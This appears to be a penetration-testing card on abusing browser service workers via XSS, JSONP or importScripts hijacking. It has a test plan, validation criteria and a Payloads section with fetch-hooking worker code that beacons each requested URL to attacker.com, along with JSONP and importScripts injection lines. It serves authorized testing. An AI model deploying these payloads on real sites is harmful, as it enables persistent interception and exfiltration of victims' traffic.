# Abusing Service Workers

`pentesting-web/xss-cross-site-scripting/abusing-service-workers.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/abusing-service-workers.md)

> An attacker who can register a malicious service worker on a vulnerable origin (via arbitrary-JS upload + XSS, vulnerable JSONP, or clobberable importScripts) gains persistent control over all the victim's interactions with that domain, even across CSP.

## Fire when you see (fingerprints)
- Origin allows uploading arbitrary .js served same-origin AND has an XSS to call navigator.serviceWorker.register
- Vulnerable JSONP endpoint whose output can be made to emit arbitrary JS (onfetch handler)
- Service worker that calls self.importScripts() with an attacker-influenceable parameter (location.search / host param)
- SW import URL/domain embedded in an HTML element (DOM Clobbering candidate)
- Existing registrations visible in DevTools Application > Service Workers or chrome://serviceworker-internals


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm the TWO required primitives on the SAME `www` origin — (a) a JS-execution sink to call `navigator.serviceWorker.register` (the target has the unauth, no-CSP `eval()` sink `?wiz_product|esv_product|utm_product=@js:…`, f#13100531) AND (b) a way to serve attacker JS from a same-origin URL with a JS MIME (upload-served-same-origin, a vulnerable JSONP endpoint, or a clobberable `importScripts` param) · *expect:* both present · *→* pass: P1 · fail (sink but no same-origin JS source — e.g. uploads only served off a vendor/CDN host (`<cdn-host>`) cross-origin): class not exploitable here, record honestly and stop.
- [P0.2] proxy on; own browser + own account; a controlled OOB collector host (used in place of `attacker.com`); DevTools Application panel / `chrome://serviceworker-internals` open.

**P1 · Surface mapping**
- [P1.1] same-origin arbitrary-JS sources on `www`: file-upload endpoints whose response is same-origin + JS-typed (avatar / support attachments — check served host and `Content-Type`), any JSONP/callback endpoint that reflects into executable JS.
- [P1.2] the execution sink to invoke `register()`: the `@js:` eval sink (no CSP ⇒ registration not CSP-blocked), plus `igSanitizeHtml`'s quote gap (escapes `&<>` but not quotes) as a secondary HTML-context XSS candidate.
- [P1.3] existing SW registrations and any `self.importScripts()` fed by `location.search` / a query param / a clobberable HTML element (DOM-clobbering candidate — the one variant that BYPASSES CSP via cross-domain import).

**P2 · Detection probes**
- [P2.1] *do:* enumerate existing SWs via DevTools Application > Service Workers and `chrome://serviceworker-internals`; inspect any registered worker for `importScripts(host+...)` where `host` comes from `location.search` / a param / an element · *expect:* a param-controlled or clobberable import URL · *→* pass: P3 (importScripts-hijack path) · fail: next.
- [P2.2] *do:* test the same-origin JS source — upload a benign `.js` (or hit the JSONP endpoint with `?callback=onfetch=...//`, card Payloads) and fetch it back · *expect:* it returns from the `www` origin with a JS-executable `Content-Type` and max SW scope ≥ the path you need (watch `Service-Worker-Allowed`) · *→* pass: P3 · fail: no same-origin JS source ⇒ class refuted here.

**P3 · Confirmation**
- [P3.1] *do:* in your OWN browser/session, use the sink to call `navigator.serviceWorker.register('<same-origin JS>', {scope:'/'})` (card Payloads) and confirm install/activate · *expect:* worker shows "activated and running" in DevTools for scope `/` = attacker-controlled SW registered on the origin · *floor: your own browser + account only.*

**P4 · Exploitation ladder**
- [P4.1] *do:* swap the registered worker for the `fetch`-hook worker from card Payloads but beacon request URLs to YOUR OWN collector, and drive only YOUR OWN navigation · *expect:* your collector receives the intercepted request URLs = persistent interception proven · *floor: demonstrate against your own session only — never register against a real victim, no `attacker.com` in the wild; unregister + clear caches after (the 24h update check does NOT auto-remove it).*

**P5 · Escalation & chaining**
- [P5.1] *do:* name the ceiling + chain — persistent origin control (fetch interception / malicious cache serving), continuous delivery if push-permission is granted, and CSP bypass via cross-domain `importScripts`; the live chain here is f#13100531 (`@js:` eval, no CSP) → `register()` → persistence. Reference `dom-clobbering.md` for the import-URL-in-HTML-element variant · *pivot condition: a same-origin JS source materializes, or an existing SW's `importScripts` param proves attacker-controllable.*

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: the same-origin JS-source req/resp (URL + `Content-Type`), the `register()` call, DevTools "activated" screenshot for scope `/`, before/after of a fetch intercepted to your collector, raw HTTP + HAR. Run the 7-Question Gate. Severity = demonstrated ceiling: persistent same-origin compromise ONLY if you actually registered + intercepted on the origin — a bare XSS without the same-origin JS source is just the underlying XSS, scored as such.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. "uploads served cross-origin on a vendor/CDN host, no www-origin JS source — refuted/blocked" or "SW registered, interception confirmed") with evidence ref into this card's results + engagement memory.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** in a headless/own browser on the target origin, the staged payload calls `navigator.serviceWorker.register(<same-origin JS>, {scope:'/'})` and a clean-context validator observes the worker reach "activated and running" for the requested scope (DevTools Application > Service Workers / `chrome://serviceworker-internals`) AND a subsequent same-origin navigation is intercepted — a benign marker request beaconed to the operator's OWN collector — not merely that the payload string appears in a response. The `register()` sink is itself confirmed by DOM-marker execution (`window.__x` / `console.log`), never `alert()`.
- **Success shapes:** same-origin uploaded `.js` (JS-executable `Content-Type`, scope permitted via `Service-Worker-Allowed`) registers and activates · JSONP endpoint reflected into an `onfetch` handler registers as a worker · `importScripts(<attacker-controlled param / DOM-clobbered host>)` loads cross-domain JS (this variant BYPASSES CSP) · fetch interception: the worker's `onfetch` beacons the requested URL to the operator collector. A payload that fires XSS but has NO same-origin JS source to register is just the underlying XSS (scored as such), not a SW confirmation.
- **Benign proof (floor):** register + intercept in your OWN browser/session only; beacon to YOUR OWN collector (no `attacker.com` in the wild); drive only your own navigation; UNREGISTER + clear caches after (the 24h update check does not auto-remove it); never register against a real victim.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: persistent same-origin control (fetch interception / malicious cache serving across the origin) = High→Critical, demonstrated ONLY if you actually registered + intercepted; CSP-bypassing cross-domain `importScripts` raises concern. Precondition (XSS sink + same-origin JS source) recorded separately.
- **Fallback:** clean deterministic oracle (SW activation for scope + an intercepted fetch to the operator collector) — no judge.

**Dedup:** per-input · key = the {same-origin JS source × register/import sink} pair (route-template of the JS source + the sink) — each source/sink combo is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inspect existing service workers via Chrome DevTools Application panel (Service Workers) or chrome://serviceworker-internals
- Look for a same-origin arbitrary-JS write primitive plus an XSS sink to execute register()
- Look for importScripts() fed by location.search, a query param, or an HTML element value (clobberable)


## Exploitation
- Upload a malicious SW that hooks fetch events and exfiltrates every requested URL to attacker.com, then register it via XSS with scope '/'
- JSONP variant: set var sw to a JSONP URL whose callback injects an onfetch handler (e.g. ?callback=onfetch=function(e){...}//) so the response registers as a worker
- importScripts hijack: control the host param so SW loads attacker's /sw_extra.js from a different domain — this BYPASSES CSP
- DOM Clobbering variant: when the importScripts URL comes from an HTML element, inject clobbering markup to point the SW at your domain


## Escalation
- Persistent control of all pages in the domain (SW intercepts fetches, serves/caches malicious responses)
- Continuous threat if push-notification permission is granted (server-driven exploit delivery without user interaction)
- CSP bypass via importScripts cross-domain load
- Command-and-control via Shadow Workers framework


## Payloads
```
self.addEventListener('fetch',(event)=>{event.waitUntil(fetch('https://attacker.com/fetch_url/'+encodeURIComponent(event.request.url),{mode:'no-cors'}).catch(()=>{}));event.respondWith(caches.match(event.request).then(r=>r||fetch(event.request)))})
navigator.serviceWorker.register('/uploaded/ws_js.js',{scope:'/'}).then(...notify attacker.com/SW/success...)
var sw="/jsonp?callback=onfetch=function(e){ e.respondWith(caches.match(e.request).then(function(response){ fetch('https://attacker.com/fetch_url/' + e.request.url) }) )}//"
sw.js: self.importScripts(searchParams.get('host') + '/sw_extra.js') // host attacker-controlled
```


## Tools
- Chrome DevTools Application panel
- chrome://serviceworker-internals
- Shadow Workers (SW C2 framework)
- DOM Invader (PortSwigger test cases)


## Notes
- Bypasses CSP via importScripts cross-domain load
- 24-hour cache-bypass update check does NOT guarantee a malicious worker is gone within 24h — old worker stays active until a changed script is fetched/installed/activated; use short worker-script cache lifetimes and a self-unregistering kill-switch worker
- Requires both an arbitrary-JS source on the origin and an execution sink (XSS) in most variants


## Related
- dom-clobbering.md

